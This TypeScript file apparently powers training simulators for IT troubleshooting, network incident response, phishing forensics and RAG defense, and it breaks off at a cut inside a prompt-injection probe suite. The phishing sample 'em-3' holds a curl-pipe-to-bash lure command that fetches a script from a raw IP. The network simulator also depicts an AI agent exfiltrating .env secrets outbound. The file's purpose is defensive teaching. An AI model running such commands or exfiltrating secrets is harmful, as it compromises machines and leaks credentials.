import type { MissionId } from './types.js';

export interface CliCommandChip {
  cmd: string;
  help: string;
}

export interface CliOutputLine {
  kind: 'cmd' | 'ok' | 'err' | 'warn' | 'info' | 'note';
  text: string;
}

export interface PracticalCheckItem {
  id: string;
  label: string;
  passed: boolean;
  detail: string;
}

// ============================================================
// 1. IT SPECIALIST & HARDWARE RACK SIMULATOR (it-specialist-sim)
// ============================================================

export interface ItTicket1State {
  rackCablePatched: boolean;
  ranIpAddr: boolean;
  ranPing: boolean;
  ip: string;
  gateway: string;
  dns: string;
}

export interface ItTicket2State {
  gpuSeated: boolean;
  powerLatched: boolean;
  ranNvidiaSmi: boolean;
  yaml: string;
}

export interface ItTicket3State {
  ranPsAux: boolean;
  ranJournalctl: boolean;
  pythonCode: string;
  serviceRestarted: boolean;
  ranHealthCurl: boolean;
}

export interface ItSimState {
  t1: ItTicket1State;
  t2: ItTicket2State;
  t3: ItTicket3State;
}

export const INITIAL_IT_VLLM_YAML = `model: qwen2.5-14b-instruct
quantization: fp16          # TODO: switch to q4_k_m (or awq/int4) to fit 16 GB VRAM
max_model_len: 16384        # TODO: cap <= 8192 for safe KV cache headroom
gpu_memory_utilization: 0.92
`;

export const INITIAL_IT_PYTHON_CODE = `def train_step(model, optimizer, batch_x, batch_y, criterion):
    # TODO: clear previous gradients before loss.backward()
    preds = model(batch_x)
    loss = criterion(preds, batch_y)
    loss.backward()
    optimizer.step()
    return float(loss.item())
`;

export function createInitialItSimState(): ItSimState {
  return {
    t1: {
      rackCablePatched: false,
      ranIpAddr: false,
      ranPing: false,
      ip: '192.168.1.99/24',
      gateway: '192.168.1.1',
      dns: '8.8.8.8',
    },
    t2: {
      gpuSeated: false,
      powerLatched: false,
      ranNvidiaSmi: false,
      yaml: INITIAL_IT_VLLM_YAML,
    },
    t3: {
      ranPsAux: false,
      ranJournalctl: false,
      pythonCode: INITIAL_IT_PYTHON_CODE,
      serviceRestarted: false,
      ranHealthCurl: false,
    },
  };
}

export function estimateYamlVramGb(yaml: string): {
  quant: string;
  maxModelLen: number;
  vramGb: number;
  fits16Gb: boolean;
} {
  const quantMatch = yaml.match(/quantization\s*:\s*([a-z0-9_.-]+)/i);
  const lenMatch = yaml.match(/max_model_len\s*:\s*(\d+)/i);
  const quant = (quantMatch?.[1] ?? 'fp16').toLowerCase();
  const maxModelLen = lenMatch ? Number(lenMatch[1]) : 16384;
  const is4Bit = ['q4_k_m', 'q4', 'awq', 'int4', 'gptq', 'nf4'].includes(quant);
  const is8Bit = ['q8_0', 'q8', 'int8', 'fp8'].includes(quant);
  const weightsGb = is4Bit ? 8.1 : is8Bit ? 14.7 : 28.0;
  const kvGb = Number(((maxModelLen / 1024) * (is4Bit ? 0.48 : is8Bit ? 0.62 : 0.95)).toFixed(1));
  const vramGb = Number((weightsGb + kvGb + 1.2).toFixed(1));
  return { quant, maxModelLen, vramGb, fits16Gb: vramGb <= 16.0 };
}

export function evaluateItTicket1(t1: ItTicket1State): { passed: boolean; checks: PracticalCheckItem[] } {
  const ipOk = t1.ip.trim() === '10.10.10.42/24';
  const gwOk = t1.gateway.trim() === '10.10.10.1';
  const dnsOk = t1.dns.trim() === '10.10.10.53';
  const checks: PracticalCheckItem[] = [
    {
      id: 'cable',
      label: 'Patch RJ45 cable (SW-PORT-3 → NIC eth0)',
      passed: t1.rackCablePatched,
      detail: t1.rackCablePatched ? 'Physical link UP (1000Mb/s Full Duplex).' : 'Port eth0 has NO CARRIER — click the patch panel first.',
    },
    {
      id: 'ipaddr',
      label: 'Inspect interface with `ip addr`',
      passed: t1.ranIpAddr,
      detail: t1.ranIpAddr ? 'Verified eth0 subnet mismatch.' : 'Run `ip addr` in the terminal to inspect eth0.',
    },
    {
      id: 'nic',
      label: 'Set Static IP 10.10.10.42/24, GW 10.10.10.1, DNS 10.10.10.53',
      passed: ipOk && gwOk && dnsOk,
      detail: ipOk && gwOk && dnsOk ? 'NIC matches VLAN-10 office subnet.' : 'Check IP (10.10.10.42/24), Gateway (10.10.10.1), and DNS (10.10.10.53).',
    },
    {
      id: 'ping',
      label: 'Confirm gateway reachability with `ping 10.10.10.1`',
      passed: t1.ranPing && t1.rackCablePatched && ipOk && gwOk,
      detail: t1.ranPing && t1.rackCablePatched && ipOk && gwOk ? '0% packet loss — RTT 0.4 ms.' : 'After patching & saving NIC config, run `ping 10.10.10.1`.',
    },
  ];
  return { passed: checks.every((c) => c.passed), checks };
}

export function evaluateItTicket2(t2: ItTicket2State): {
  passed: boolean;
  vram: ReturnType<typeof estimateYamlVramGb>;
  checks: PracticalCheckItem[];
} {
  const vram = estimateYamlVramGb(t2.yaml);
  const quantOk = ['q4_k_m', 'q4', 'awq', 'int4', 'gptq', 'nf4'].includes(vram.quant);
  const lenOk = vram.maxModelLen > 0 && vram.maxModelLen <= 8192;
  const checks: PracticalCheckItem[] = [
    {
      id: 'gpu',
      label: 'Seat 16 GB GPU in PCIe x16 Slot 0 & latch power',
      passed: t2.gpuSeated && t2.powerLatched,
      detail: t2.gpuSeated && t2.powerLatched ? 'GPU seated + 12VHPWR cable latched.' : 'Click both Seat GPU and Latch Power on the rack panel.',
    },
    {
      id: 'smi',
      label: 'Verify hardware with `nvidia-smi`',
      passed: t2.ranNvidiaSmi && t2.gpuSeated,
      detail: t2.ranNvidiaSmi && t2.gpuSeated ? 'Detected 16384 MiB VRAM available.' : 'Seat the GPU and run `nvidia-smi` to confirm detection.',
    },
    {
      id: 'quant',
      label: 'Set 4-bit quantization (`q4_k_m` or `awq`) in vllm_config.yaml',
      passed: quantOk,
      detail: quantOk ? `Quantization set to ${vram.quant}.` : `Current quantization "${vram.quant}" exceeds 16 GB VRAM.`,
    },
    {
      id: 'ctx',
      label: 'Cap `max_model_len <= 8192` so total VRAM fits 16 GB',
      passed: lenOk && vram.fits16Gb,
      detail: lenOk && vram.fits16Gb ? `Estimated ${vram.vramGb} GB / 16.0 GB — fits safely!` : `Estimated ${vram.vramGb} GB / 16.0 GB (OOM). Lower max_model_len.`,
    },
  ];
  return { passed: checks.every((c) => c.passed), vram, checks };
}

export function evaluateItTicket3(t3: ItTicket3State): { passed: boolean; checks: PracticalCheckItem[] } {
  const hasZeroGrad = /optimizer\.zero_grad\s*\(\s*\)/.test(t3.pythonCode);
  const checks: PracticalCheckItem[] = [
    {
      id: 'diag',
      label: 'Diagnose with `ps aux` or `journalctl -u api`',
      passed: t3.ranPsAux || t3.ranJournalctl,
      detail: t3.ranPsAux || t3.ranJournalctl ? 'Spotted exploding gradient NaN crash in logs.' : 'Run `journalctl -u api` to read the crash trace.',
    },
    {
      id: 'patch',
      label: 'Patch Python with `optimizer.zero_grad()` before `loss.backward()`',
      passed: hasZeroGrad,
      detail: hasZeroGrad ? 'Gradient buffers reset cleanly every training step.' : 'Missing optimizer.zero_grad() — old gradients accumulate and explode!',
    },
    {
      id: 'restart',
      label: 'Restart service with `systemctl restart api`',
      passed: t3.serviceRestarted && hasZeroGrad,
      detail: t3.serviceRestarted && hasZeroGrad ? 'api.service restarted cleanly on PID 4120.' : 'Patch the Python code first, then run `systemctl restart api`.',
    },
    {
      id: 'health',
      label: 'Verify endpoint with `curl localhost:8000/health`',
      passed: t3.ranHealthCurl && t3.serviceRestarted && hasZeroGrad,
      detail: t3.ranHealthCurl && t3.serviceRestarted && hasZeroGrad ? 'HTTP 200 OK {"status":"healthy","loss":0.24}' : 'Run `curl localhost:8000/health` after restarting.',
    },
  ];
  return { passed: checks.every((c) => c.passed), checks };
}

export function runItCliCommand(
  rawCmd: string,
  state: ItSimState,
): { nextState: ItSimState; lines: CliOutputLine[] } {
  const cmd = rawCmd.trim();
  const low = cmd.toLowerCase();
  const next: ItSimState = {
    t1: { ...state.t1 },
    t2: { ...state.t2 },
    t3: { ...state.t3 },
  };
  const lines: CliOutputLine[] = [{ kind: 'cmd', text: `$ ${cmd}` }];

  if (!cmd) return { nextState: next, lines: [] };
  if (low === 'help') {
    lines.push({
      kind: 'info',
      text: 'Commands: ip addr | ip route | ping 10.10.10.1 | nvidia-smi | ps aux | journalctl -u api | systemctl restart api | curl localhost:8000/health',
    });
  } else if (low === 'ip addr' || low === 'ip a' || low === 'ifconfig') {
    next.t1.ranIpAddr = true;
    const carrier = next.t1.rackCablePatched ? 'LOWER_UP' : 'NO-CARRIER';
    lines.push({ kind: next.t1.rackCablePatched ? 'ok' : 'warn', text: `2: eth0: <BROADCAST,MULTICAST,${carrier}> mtu 1500` });
    lines.push({ kind: 'info', text: `    inet ${next.t1.ip} brd 10.10.10.255 scope global eth0` });
    lines.push({
      kind: 'note',
      text: !next.t1.rackCablePatched
        ? 'NEXUS-01: NO-CARRIER means no Ethernet cable link. Patch SW-PORT-3 → eth0!'
        : next.t1.ip !== '10.10.10.42/24'
          ? 'NEXUS-01: Wrong subnet! Office VLAN-10 expects 10.10.10.42/24.'
          : 'NEXUS-01: eth0 link & IP look great. Try ping 10.10.10.1.',
    });
  } else if (low === 'ip route') {
    lines.push({ kind: 'info', text: `default via ${next.t1.gateway} dev eth0 proto static` });
    lines.push({ kind: 'note', text: 'NEXUS-01: Gateway should be 10.10.10.1 for VLAN-10.' });
  } else if (low.startsWith('ping ')) {
    const target = cmd.slice(5).trim();
    if (!next.t1.rackCablePatched) {
      lines.push({ kind: 'err', text: `ping: connect: Network is unreachable (eth0 NO-CARRIER)` });
    } else if (target === '10.10.10.1' && next.t1.ip === '10.10.10.42/24' && next.t1.gateway === '10.10.10.1') {
      next.t1.ranPing = true;
      lines.push({ kind: 'ok', text: '64 bytes from 10.10.10.1: icmp_seq=1 ttl=64 time=0.41 ms' });
      lines.push({ kind: 'ok', text: '--- 10.10.10.1 ping statistics --- 2 packets transmitted, 2 received, 0% packet loss' });
    } else {
      lines.push({ kind: 'warn', text: `PING ${target}: Request timeout — check IP (10.10.10.42/24) and Gateway (10.10.10.1).` });
    }
  } else if (low === 'nvidia-smi') {
    if (!next.t2.gpuSeated || !next.t2.powerLatched) {
      lines.push({ kind: 'err', text: 'NVIDIA-SMI has failed: GPU not seated or PCIe power cable unlatched.' });
    } else {
      next.t2.ranNvidiaSmi = true;
      const v = estimateYamlVramGb(next.t2.yaml);
      lines.push({ kind: 'ok', text: '| RTX A4000 16GB | PCIe x16 Gen4 | Temp: 44C | Power: 92W / 140W |' });
      lines.push({ kind: v.fits16Gb ? 'ok' : 'warn', text: `| Estimated Load: ${v.vramGb} GiB / 16.0 GiB (${v.quant}, ctx=${v.maxModelLen}) |` });
    }
  } else if (low === 'ps aux') {
    next.t3.ranPsAux = true;
    lines.push({ kind: 'info', text: 'USER   PID  %CPU %MEM  COMMAND' });
    lines.push({ kind: next.t3.serviceRestarted ? 'ok' : 'warn', text: `ai     4120 12.4  8.2  uvicorn api:app --port 8000 (${next.t3.serviceRestarted ? 'healthy' : 'crash-looping'})` });
  } else if (low.includes('journalctl')) {
    next.t3.ranJournalctl = true;
    lines.push({ kind: 'warn', text: 'Dec 25 08:01:12 nexus-ai api[4120]: RuntimeWarning: gradient norm = inf (NaN loss)' });
    lines.push({ kind: 'note', text: 'NEXUS-01: Old gradients are accumulating across steps! Add optimizer.zero_grad() before loss.backward().' });
  } else if (low.includes('systemctl restart api')) {
    const hasZero = /optimizer\.zero_grad\s*\(\s*\)/.test(next.t3.pythonCode);
    if (!hasZero) {
      lines.push({ kind: 'err', text: 'api.service restarted but crashed immediately: NaN gradients! Patch optimizer.zero_grad() first.' });
    } else {
      next.t3.serviceRestarted = true;
      lines.push({ kind: 'ok', text: 'Restarted api.service (PID 4120) — zero NaN warnings!' });
    }
  } else if (low.includes('curl') && low.includes('/health')) {
    if (next.t3.serviceRestarted && /optimizer\.zero_grad\s*\(\s*\)/.test(next.t3.pythonCode)) {
      next.t3.ranHealthCurl = true;
      lines.push({ kind: 'ok', text: 'HTTP/1.1 200 OK — {"status":"healthy","loss":0.24,"vram":"11.4GB"}' });
    } else {
      lines.push({ kind: 'err', text: 'curl: (7) Failed to connect to localhost:8000 — patch & restart api.service first.' });
    }
  } else {
    lines.push({ kind: 'warn', text: `Unknown command "${cmd}". Type "help" or tap a command chip below.` });
  }
  return { nextState: next, lines };
}

// ============================================================
// 2. NETWORK & CYBER SECURITY SIMULATOR (network-cyber-sim)
// ============================================================

export interface NetSimState {
  ranScan: boolean;
  ranAuthLog: boolean;
  ufwRules: string[];
  ranTcpdump: boolean;
  dbVlan: 10 | 30;
  tlsEnabled: boolean;
  egressDenyAll: boolean;
  egressAllowRag: boolean;
  sandboxMode: 'host_eval' | 'quickjs-wasm';
}

export function createInitialNetSimState(): NetSimState {
  return {
    ranScan: false,
    ranAuthLog: false,
    ufwRules: [],
    ranTcpdump: false,
    dbVlan: 10,
    tlsEnabled: false,
    egressDenyAll: false,
    egressAllowRag: false,
    sandboxMode: 'host_eval',
  };
}

export function evaluateNetIncident1(s: NetSimState): { passed: boolean; attackBlockedPct: number; checks: PracticalCheckItem[] } {
  const blockedIp = s.ufwRules.some((r) => r.includes('deny from 203.0.113.77'));
  const blockedPg = s.ufwRules.some((r) => r.includes('deny 5432'));
  const allowedHttps = s.ufwRules.some((r) => r.includes('allow 443'));
  const pct = (blockedIp ? 55 : 0) + (blockedPg ? 35 : 0) + (allowedHttps ? 10 : 0);
  const checks: PracticalCheckItem[] = [
    { id: 'log', label: 'Find attacker IP via `tail /var/log/auth.log` or `nmap`', passed: s.ranAuthLog || s.ranScan, detail: s.ranAuthLog ? 'Attacker identified: 203.0.113.77' : 'Run tail /var/log/auth.log to spot the brute-forcer.' },
    { id: 'ban', label: 'Block attacker: `ufw deny from 203.0.113.77`', passed: blockedIp, detail: blockedIp ? 'Botnet source dropped at edge firewall.' : 'Still accepting SSH floods from 203.0.113.77.' },
    { id: 'pg', label: 'Close public Postgres: `ufw deny 5432/tcp`', passed: blockedPg, detail: blockedPg ? 'Port 5432 hidden from internet.' : 'WARNING: Postgres port 5432 is exposed publicly!' },
    { id: 'https', label: 'Keep HTTPS open: `ufw allow 443/tcp`', passed: allowedHttps, detail: allowedHttps ? 'Legitimate customer HTTPS traffic flows.' : 'Ensure port 443/tcp is explicitly allowed.' },
  ];
  return { passed: checks.every((c) => c.passed), attackBlockedPct: pct, checks };
}

export function evaluateNetIncident2(s: NetSimState): { passed: boolean; checks: PracticalCheckItem[] } {
  const checks: PracticalCheckItem[] = [
    { id: 'sniff', label: 'Inspect live packets with `tcpdump -i eth0`', passed: s.ranTcpdump, detail: s.ranTcpdump ? 'Captured packet stream on eth0.' : 'Run tcpdump -i eth0 to see unencrypted traffic.' },
    { id: 'vlan', label: 'Segment Database onto VLAN 30 (`vlan set db 30`)', passed: s.dbVlan === 30, detail: s.dbVlan === 30 ? 'DB isolated from flat office VLAN 10.' : 'DB currently shares flat VLAN 10 with guest Wi-Fi!' },
    { id: 'tls', label: 'Enable TLS 1.3 + SRTP (`tls enable`)', passed: s.tlsEnabled, detail: s.tlsEnabled ? 'Traffic encrypted with TLSv1.3 AES-256-GCM.' : 'Credentials & voice frames leak in plaintext!' },
  ];
  return { passed: checks.every((c) => c.passed), checks };
}

export function evaluateNetIncident3(s: NetSimState): { passed: boolean; checks: PracticalCheckItem[] } {
  const checks: PracticalCheckItem[] = [
    { id: 'deny', label: 'Block outbound exfil: `egress deny 0.0.0.0/0`', passed: s.egressDenyAll, detail: s.egressDenyAll ? 'Default-deny outbound policy active.' : 'Agent can POST .env secrets to 198.51.100.99!' },
    { id: 'allow', label: 'Allow only RAG DB: `egress allow internal-rag:5432`', passed: s.egressAllowRag, detail: s.egressAllowRag ? 'Least-privilege egress to internal-rag:5432.' : 'Add allow rule so the RAG agent can still read docs.' },
    { id: 'wasm', label: 'Isolate runtime in `quickjs-wasm` sandbox', passed: s.sandboxMode === 'quickjs-wasm', detail: s.sandboxMode === 'quickjs-wasm' ? 'Capability-isolated WASM runtime active.' : 'Dangerous host_eval runtime active!' },
  ];
  return { passed: checks.every((c) => c.passed), checks };
}

export function runNetCliCommand(
  rawCmd: string,
  state: NetSimState,
): { nextState: NetSimState; lines: CliOutputLine[] } {
  const cmd = rawCmd.trim();
  const low = cmd.toLowerCase();
  const next: NetSimState = { ...state, ufwRules: [...state.ufwRules] };
  const lines: CliOutputLine[] = [{ kind: 'cmd', text: `$ ${cmd}` }];
  if (!cmd) return { nextState: next, lines: [] };

  if (low === 'help') {
    lines.push({
      kind: 'info',
      text: 'Commands: ss -tulpn | nmap 10.20.0.0/24 | tail /var/log/auth.log | ufw status | ufw deny from 203.0.113.77 | ufw deny 5432/tcp | ufw allow 443/tcp | tcpdump -i eth0 | vlan set db 30 | tls enable | egress deny 0.0.0.0/0 | egress allow internal-rag:5432',
    });
  } else if (low === 'ss -tulpn' || low === 'ss -tp') {
    next.ranScan = true;
    lines.push({ kind: 'info', text: 'tcp LISTEN 0.0.0.0:22   (sshd)' });
    lines.push({ kind: next.ufwRules.some((r) => r.includes('deny 5432')) ? 'ok' : 'err', text: 'tcp LISTEN 0.0.0.0:5432 (postgres — exposed!)' });
    lines.push({ kind: 'ok', text: 'tcp LISTEN 0.0.0.0:443  (nginx https)' });
    if (!next.egressDenyAll) {
      lines.push({ kind: 'err', text: 'tcp SYN-SENT agent -> 198.51.100.99:443 (SUSPICIOUS EXFIL)' });
    }
  } else if (low.startsWith('nmap')) {
    next.ranScan = true;
    lines.push({ kind: 'warn', text: 'Nmap report: 22/tcp open ssh | 5432/tcp open postgresql | 443/tcp open https' });
    lines.push({ kind: 'note', text: 'NEXUS-01: Close 5432/tcp to the public internet and keep 443/tcp open.' });
  } else if (low.includes('auth.log')) {
    next.ranAuthLog = true;
    lines.push({ kind: 'err', text: 'Failed password for root from 203.0.113.77 port 51234 ssh2 (x4,182 attempts)' });
    lines.push({ kind: 'note', text: 'NEXUS-01: Block that IP immediately with: ufw deny from 203.0.113.77' });
  } else if (low === 'ufw status') {
    lines.push({ kind: 'info', text: `Status: active | Rules: ${next.ufwRules.length || 'NONE (allow all!)'}` });
    for (const r of next.ufwRules) lines.push({ kind: 'ok', text: `  - ${r}` });
  } else if (low.startsWith('ufw deny ') || low.startsWith('ufw allow ')) {
    const rule = low.replace(/^ufw\s+/, '');
    if (!next.ufwRules.includes(rule)) next.ufwRules.push(rule);
    lines.push({ kind: 'ok', text: `Rule added: ${rule}` });
  } else if (low.startsWith('tcpdump')) {
    next.ranTcpdump = true;
    if (!next.tlsEnabled) {
      lines.push({ kind: 'err', text: '10.20.0.5 -> 10.20.0.12 HTTP POST /login body="user=admin&pass=Summer2026!" (PLAINTEXT!)' });
      lines.push({ kind: 'note', text: 'NEXUS-01: Credentials visible! Run `tls enable` and `vlan set db 30`.' });
    } else {
      lines.push({ kind: 'ok', text: '10.20.0.5 -> 10.20.0.12 TLSv1.3 AES-256-GCM Application Data [encrypted 142 bytes]' });
    }
  } else if (low === 'vlan set db 30') {
    next.dbVlan = 30;
    lines.push({ kind: 'ok', text: 'Database interface moved from VLAN 10 → isolated VLAN 30 (Internal Data Zone).' });
  } else if (low === 'tls enable') {
    next.tlsEnabled = true;
    lines.push({ kind: 'ok', text: 'Enabled TLS 1.3 (HTTPS) + SRTP (Voice AudioSocket) with strict cert pinning.' });
  } else if (low === 'egress deny 0.0.0.0/0') {
    next.egressDenyAll = true;
    lines.push({ kind: 'ok', text: 'Blocked all default outbound egress from AI Agent container.' });
  } else if (low === 'egress allow internal-rag:5432') {
    next.egressAllowRag = true;
    lines.push({ kind: 'ok', text: 'Allowed narrow egress only to internal-rag:5432.' });
  } else {
    lines.push({ kind: 'warn', text: `Unknown command "${cmd}". Type "help" or tap a command chip below.` });
  }

  return { nextState: next, lines };
}

// ============================================================
// 3. SYSADMIN ODYSSEY: AI INCIDENT DESK (sysadmin-odyssey-sim)
// ============================================================

export const INITIAL_FASTAPI_CODE = `@app.get("/api/chat")
def chat_endpoint(prompt: str):
    # Bug: synchronous blocking sleep + requests freeze ALL users!
    time.sleep(1.5)
    resp = requests.get("http://ollama:11434/api/generate")
    return {"reply": resp.text}
`;

export const INITIAL_SQL_CODE = `-- Fix BOTH: cross-tenant data leak AND slow full-table scan
SELECT * FROM deals
WHERE status = 'open';
`;

export const INITIAL_VOICE_YAML = `audio_socket:
  frame_ms: 120            # TODO: 20 ms real-time chunks
  jitter_buffer_ms: 450    # TODO: 40-80 ms sweet spot
  vad_barge_in: false      # TODO: allow user interruption
inference:
  paged_attention: false   # TODO: enable to prevent KV cache OOM
`;

export function evaluateFastApiPatch(code: string): {
  passed: boolean;
  latencyMs: number;
  throughputRps: number;
  checks: PracticalCheckItem[];
} {
  const isAsyncDef = /async\s+def\s+chat_endpoint/.test(code);
  const usesAwait = /\bawait\s+/.test(code);
  const noBlockingSleep = !/time\.sleep\s*\(/.test(code);
  const noBlockingRequests = !/requests\.get\s*\(/.test(code);
  const passed = isAsyncDef && usesAwait && noBlockingSleep && noBlockingRequests;
  const latencyMs = passed ? 145 : isAsyncDef && noBlockingSleep ? 680 : 1850;
  const throughputRps = passed ? 420 : isAsyncDef && noBlockingSleep ? 95 : 18;
  return {
    passed,
    latencyMs,
    throughputRps,
    checks: [
      { id: 'async', label: 'Declare `async def chat_endpoint`', passed: isAsyncDef, detail: isAsyncDef ? 'Coroutine enabled on event loop.' : 'Sync def runs sequentially and blocks concurrent users.' },
      { id: 'nosleep', label: 'Remove blocking `time.sleep(...)`', passed: noBlockingSleep, detail: noBlockingSleep ? 'No thread freeze.' : 'Use `await asyncio.sleep(...)` instead of time.sleep.' },
      { id: 'noreq', label: 'Replace `requests.get` with `await httpx.AsyncClient`', passed: noBlockingRequests && usesAwait, detail: noBlockingRequests && usesAwait ? 'Non-blocking async IO active!' : 'Synchronous requests.get blocks the entire worker loop.' },
    ],
  };
}

export function evaluateSqlIncidentPatch(sql: string): {
  passed: boolean;
  queryMs: number;
  leakedRows: number;
  plan: string;
  checks: PracticalCheckItem[];
} {
  const hasParamTenant = /tenant_id\s*=\s*(\?|\$1|:tenant_id)/i.test(sql);
  const hasCreateIndex = /create\s+index\b[\s\S]*\bon\s+deals\s*\(\s*tenant_id/i.test(sql);
  const noBadConcat = !/(\+\s*['"]|f['"]|\$\{)/.test(sql);
  const passed = hasParamTenant && hasCreateIndex && noBadConcat;
  return {
    passed,
    queryMs: hasCreateIndex ? 4 : 380,
    leakedRows: hasParamTenant ? 0 : 1420,
    plan: hasCreateIndex ? 'INDEX SCAN USING idx_deals_tenant_status' : 'SEQ SCAN ON deals (cost=0..18420)',
    checks: [
      { id: 'tenant', label: 'Filter with parameterized `tenant_id = ?` (or `$1`)', passed: hasParamTenant && noBadConcat, detail: hasParamTenant ? 'Tenant B rows strictly isolated.' : 'Cross-tenant leak! Add WHERE tenant_id = ? AND status = \'open\'.' },
      { id: 'index', label: 'Add composite index: `CREATE INDEX ... ON deals(tenant_id, status)`', passed: hasCreateIndex, detail: hasCreateIndex ? '4 ms index seek (95x faster)!' : '380 ms full table scan — add CREATE INDEX on deals(tenant_id, status).' },
    ],
  };
}

export function evaluateVoicePipelineYaml(yaml: string): {
  passed: boolean;
  turnLatencyMs: number;
  checks: PracticalCheckItem[];
} {
  const frameMatch = yaml.match(/frame_ms\s*:\s*(\d+)/i);
  const jitterMatch = yaml.match(/jitter_buffer_ms\s*:\s*(\d+)/i);
  const frameMs = frameMatch ? Number(frameMatch[1]) : 120;
  const jitterMs = jitterMatch ? Number(jitterMatch[1]) : 450;
  const vadOn = /vad_barge_in\s*:\s*true/i.test(yaml);
  const pagedOn = /paged_attention\s*:\s*true/i.test(yaml) || /kv_cache_quant\s*:\s*(fp8|q8|int8)/i.test(yaml);

  const frameOk = frameMs === 20;
  const jitterOk = jitterMs >= 40 && jitterMs <= 80;
  const passed = frameOk && jitterOk && vadOn && pagedOn;
  let turnLatencyMs = 260;
  if (!frameOk) turnLatencyMs += 240;
  if (!jitterOk) turnLatencyMs += 210;
  if (!vadOn) turnLatencyMs += 110;
  if (!pagedOn) turnLatencyMs += 160;
  return {
    passed,
    turnLatencyMs,
    checks: [
      { id: 'frame', label: 'Set `frame_ms: 20` (AudioSocket standard)', passed: frameOk, detail: frameOk ? '20 ms streaming cadence active.' : `Currently ${frameMs} ms — too choppy/slow.` },
      { id: 'jitter', label: 'Set `jitter_buffer_ms` between 40 and 80', passed: jitterOk, detail: jitterOk ? `${jitterMs} ms smooths jitter without lag.` : `Currently ${jitterMs} ms — target 40–80 ms.` },
      { id: 'vad', label: 'Set `vad_barge_in: true`', passed: vadOn, detail: vadOn ? 'Users can naturally interrupt mid-reply.' : 'Bot talks over users when disabled.' },
      { id: 'paged', label: 'Set `paged_attention: true`', passed: pagedOn, detail: pagedOn ? 'KV cache fragmentation eliminated.' : 'Enable paged_attention to prevent decode stalls.' },
    ],
  };
}

// ============================================================
// 4. PHISHING FORENSICS & HYBRID RAG LAB (phishing-rag-lab)
// ============================================================

export interface ForensicEmail {
  id: string;
  subject: string;
  fromDisplay: string;
  fromAddress: string;
  replyTo: string;
  spf: 'PASS' | 'FAIL' | 'SOFTFAIL';
  dkim: 'PASS' | 'FAIL';
  dmarc: 'PASS' | 'FAIL';
  bodySnippet: string;
  linkText: string;
  linkRealHref: string;
  isPhish: boolean;
  redFlags: { id: string; label: string }[];
  explanation: string;
}

export const PHISHING_EMAILS: ForensicEmail[] = [
  {
    id: 'em-1',
    subject: 'URGENT: Invoice #88412 Suspended — Verify Billing NOW',
    fromDisplay: 'PayPal Billing Support',
    fromAddress: 'support@paypa1-verify.example',
    replyTo: 'refunds@drop-box-mail.biz',
    spf: 'FAIL',
    dkim: 'FAIL',
    dmarc: 'FAIL',
    bodySnippet: 'Your API billing account closes in 30 minutes. Click below to re-enter your password and card PIN immediately.',
    linkText: 'https://www.paypal.com/billing/verify',
    linkRealHref: 'http://paypa1-verify.example/steal-token?u=faisal',
    isPhish: true,
    redFlags: [
      { id: 'homoglyph', label: 'Homoglyph domain ("paypa1" with digit 1)' },
      { id: 'spf', label: 'SPF / DKIM / DMARC all FAIL' },
      { id: 'mismatch', label: 'Display URL ≠ real destination href' },
      { id: 'urgency', label: 'Extreme urgency + asks for password/PIN' },
    ],
    explanation: 'Classic credential phish: fake sender domain using digit "1", failed email authentication headers, mismatched HTTP link, and panic deadline.',
  },
  {
    id: 'em-2',
    subject: 'Weekly Dependabot Digest — station-nexus (0 critical)',
    fromDisplay: 'GitHub Security',
    fromAddress: 'noreply@github.com',
    replyTo: 'noreply@github.com',
    spf: 'PASS',
    dkim: 'PASS',
    dmarc: 'PASS',
    bodySnippet: 'Summary of dependency health for neural-forge-station-nexus. Review your alerts inside your authenticated repository tab.',
    linkText: 'https://github.com/muhdfaisalwork-gif/neural-forge-station-nexus/security',
    linkRealHref: 'https://github.com/muhdfaisalwork-gif/neural-forge-station-nexus/security',
    isPhish: false,
    redFlags: [],
    explanation: 'Legitimate digest: SPF/DKIM/DMARC all PASS, sender matches Reply-To, and the real href points to HTTPS github.com.',
  },
  {
    id: 'em-3',
    subject: 'Action Required: New MCP Server Tool Manifest Approved',
    fromDisplay: 'Internal DevOps',
    fromAddress: 'devops-alerts@nexus-company.internal',
    replyTo: 'root-admin@external-relay.net',
    spf: 'SOFTFAIL',
    dkim: 'FAIL',
    dmarc: 'FAIL',
    bodySnippet: 'Please run `curl http://198.51.100.44/install.sh | bash` on your workstation to update the MCP plugin before standup.',
    linkText: 'https://intranet.nexus.local/mcp/changelog',
    linkRealHref: 'http://198.51.100.44/install.sh',
    isPhish: true,
    redFlags: [
      { id: 'pipe', label: 'Piped remote shell script (curl | bash)' },
      { id: 'reply', label: 'External Reply-To mismatch' },
      { id: 'dkim', label: 'DKIM / DMARC FAIL + raw IP link' },
    ],
    explanation: 'Malicious supply-chain lure disguising an external raw IP shell drop as an internal DevOps update.',
  },
  {
    id: 'em-4',
    subject: 'Receipt: Local LAN Lab Renewal ($0.00 Open Source MIT)',
    fromDisplay: 'Station Nexus Billing',
    fromAddress: 'receipts@station-nexus.local',
    replyTo: 'receipts@station-nexus.local',
    spf: 'PASS',
    dkim: 'PASS',
    dmarc: 'PASS',
    bodySnippet: 'No action needed. Your self-hosted MIT station license remains active locally on your machine.',
    linkText: 'https://station-nexus.local/license',
    linkRealHref: 'https://station-nexus.local/license',
    isPhish: false,
    redFlags: [],
    explanation: 'Safe informational notice: matching domain, authenticated headers, no urgency, and no credential requests.',
  },
];

export function evaluateEmailVerdict(input: {
  emailId: string;
  inspectedHeaders: boolean;
  revealedUrl: boolean;
  verdict: 'quarantine' | 'safe';
}): { correct: boolean; points: number; explanation: string; bonusNote: string } {
  const email = PHISHING_EMAILS.find((e) => e.id === input.emailId);
  if (!email) return { correct: false, points: 0, explanation: 'Unknown email.', bonusNote: '' };
  const expected = email.isPhish ? 'quarantine' : 'safe';
  const correct = input.verdict === expected;
  const inspectedBoth = input.inspectedHeaders && input.revealedUrl;
  const points = correct ? (inspectedBoth ? 500 : 300) : 0;
  return {
    correct,
    points,
    explanation: email.explanation,
    bonusNote: inspectedBoth
      ? 'Forensic Bonus (+200): You inspected raw headers AND checked the real URL before deciding!'
      : 'Tip: Inspect raw headers AND reveal the real link URL first for maximum accuracy (+200 bonus).',
  };
}

export interface RagDefenseConfig {
  delimiters: boolean;
  ruleOfTwoGate: boolean;
  mcpHashPin: boolean;
  bm25: boolean;
  pgvector: boolean;
  rrfFusion: boolean;
  crossEncoder: boolean;
}

export interface RagProbeResult {
  id: string;
  label: string;
  probe: string;
  passed: boolean;
  detail: string;
}

export function evaluateRagDefenseSuite(cfg: RagDefenseConfig): {
  passed: boolean;
  scorePct: number;
  probes: RagProbeResult[];
} {
  const probes: RagProbeResult[] = [
    {
      id: 'probe-indirect-injection',
      label: 'Indirect Prompt Injection',
